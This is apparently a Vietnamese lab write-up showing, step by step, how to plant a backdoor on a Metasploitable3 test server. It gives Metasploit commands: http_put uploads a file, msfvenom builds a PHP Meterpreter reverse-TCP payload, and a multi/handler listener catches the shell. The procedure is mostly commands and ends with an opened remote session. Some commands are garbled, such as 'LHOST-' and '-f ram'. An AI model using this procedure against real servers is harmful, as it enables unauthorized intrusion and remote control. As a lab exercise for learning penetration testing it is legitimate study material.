---
title: "LAB EG5 - Cách tạo và upload backdoor lên server mục tiêu cần kiểm định bảo mật."
date: 2021-06-16
category: "LEGAL-HACKING"
excerpt: "Search -s http 10.0.2.4"
draft: false
---05 Tháng Sáu 2021

8:50 SA

Search -s http 10.0.2.4

Search http\_put type:auxiliary

Set RHOSTS 10.0.2.4

set PATH /uploads

Mở thêm terminal tạo file php bằng msfvenom để upload lên server để backdoor

Msfvenom -p php/meterpreter/reverse\_tcp LHOST-10.0.2.5 LPORT-8585 -f ram -o intro.php

 Quay trở lại terminal trước tiếp tục uploads file backdoor vừa mới tạo lên.

Set filename intro.php

Set FILEDATA file:/root/Desktop/server/intro.php

 Nếu lỗi thì hãy tạo 1 file cùng tên đuôi txt

Sau đó unset file rồi trỏ lại file txt.

Sau đo unset file rồi trỏ tiếp file php là được.

Quay lại trình duyệt kiểm tra file đã được up chưa nếu chưa thì làm lại như trên. Nếu được thì tiếp tục trở lại terminal tạo kênh lắng nghe trên kali

Back

Use exploit/multi/handler

Options

Show payloads

Set payload php/meterpreter/reverse\_tcp

Options

Exploit

Trở lại trình duyệt click vào file để kali lắng nghe vào tạo đg hầm.

B1 khởi động kali-linux và metasploitable3

Mở terminal

\# msfdb init                                                                            

\# msfconsole -q

msf6 > services

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-21.png)

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-22.png)

Chúng ta đã thấy được máy metasploitable3 mở các port chúng ta chú ý port 8585:

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-23.png)

Đây là nơi chứa các file của web lát nữa chúng ta sẽ uploads file backdoor lên đây:

B2 chúng ta tìm các modules để khai thác:

msf6 > search http\_put type:auxiliary

chúng ta dùng module này:

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-24.png)

Set module luôn bằng câu lệnh:

msf6 > use auxiliary/scanner/http/http\_put

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-25.png)

Tiếp theo set các điều kiện :

msf6 auxiliary(scanner/http/http\_put) > set RHOST 10.0.2.6

RHOST => 10.0.2.6

msf6 auxiliary(scanner/http/http\_put) > set RPORT 8585

RPORT => 8585

msf6 auxiliary(scanner/http/http\_put) > set PATH /uploads

PATH => /uploads msf6 auxiliary(scanner/http/http\_put) > options

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-26.png)

trong bài này chúng ta cần set thêm filename và filedata nữa: file này thật ra chúng ta tạo ra để backdoor.

để là được đều đó chúng ta mở terminal mới tạo file có tên là upload.php bằng msfvenom như sau:

┌──(root💀kali)-\[~\]

└─# msfvenom -p php/meterpreter/reverse\_tcp LHOST-10.0.2.15 LPORT-8585 -f raw -o upload1.php

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-27.png)

Sau khi tạo xong file upload sẽ nằm trong home chúng ta cut ra Desktop tạo thư mục tên là server

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-28.png)

Sau khi chúng ta tạo xong set tiếp theo là filenaame và filedata theo câu lệnh:

set FILENAME upload1.php

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-29.png)

set FILEDATA /root/Desktop/server/upload1.php

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-30.png)

run

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-31.png)

sau khi run thành công quya lại trình duyệt em file đã upload lên chưa:

http://10.0.2.6:8585/uploads/

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-32.png)

Nhưng vậy mọi thức có vẽ ổn hết rồi phải không, thật ra chúng ta mới set và uploads backdoor thôi, bây giờ chúng ta tạo kênh lắng nghe nữa: @@

Dùng lệnh back về để thoát khỏi module:

msf6 auxiliary(scanner/http/http\_put) > back

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-33.png)

Chúng ta vào vào module handler đây là kênh lắng nghe.

msf6 > use exploit/multi/handler

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-34.png)

Set payloads cho kênh lắng nghe bằng tcp:

msf6 exploit(multi/handler) > set payload php/meterpreter/reverse\_tcp

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-35.png)

msf6 exploit(multi/handler) > options

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-36.png)

câu lệnh options chúng ta hầu như quen tay rồi thì phải. Để kiểm tra lại hình như thiếu LHOST thì phải kk:

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-37.png)

\[\*\] Meterpreter session 1 opened (10.0.2.15:4444 -> 10.0.2.6:49296) at 2021-06-06 08:47:49 -0400

Exploit để lắng nghe; như vậy kênh đã mở việc còn lại là đợi quản trị viên thấy file là lạ click vào thôi;

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-38.png)

![](/images/lab-eg5-cach-tao-va-upload-backdoor-len-server-muc-tieu-can-kiem-dinh-bao-mat-anh-39.png)

Chúng ta đã lắng nghe thành công và vào được server web rồi nhe. Hết sức nguy hiểm phải không.
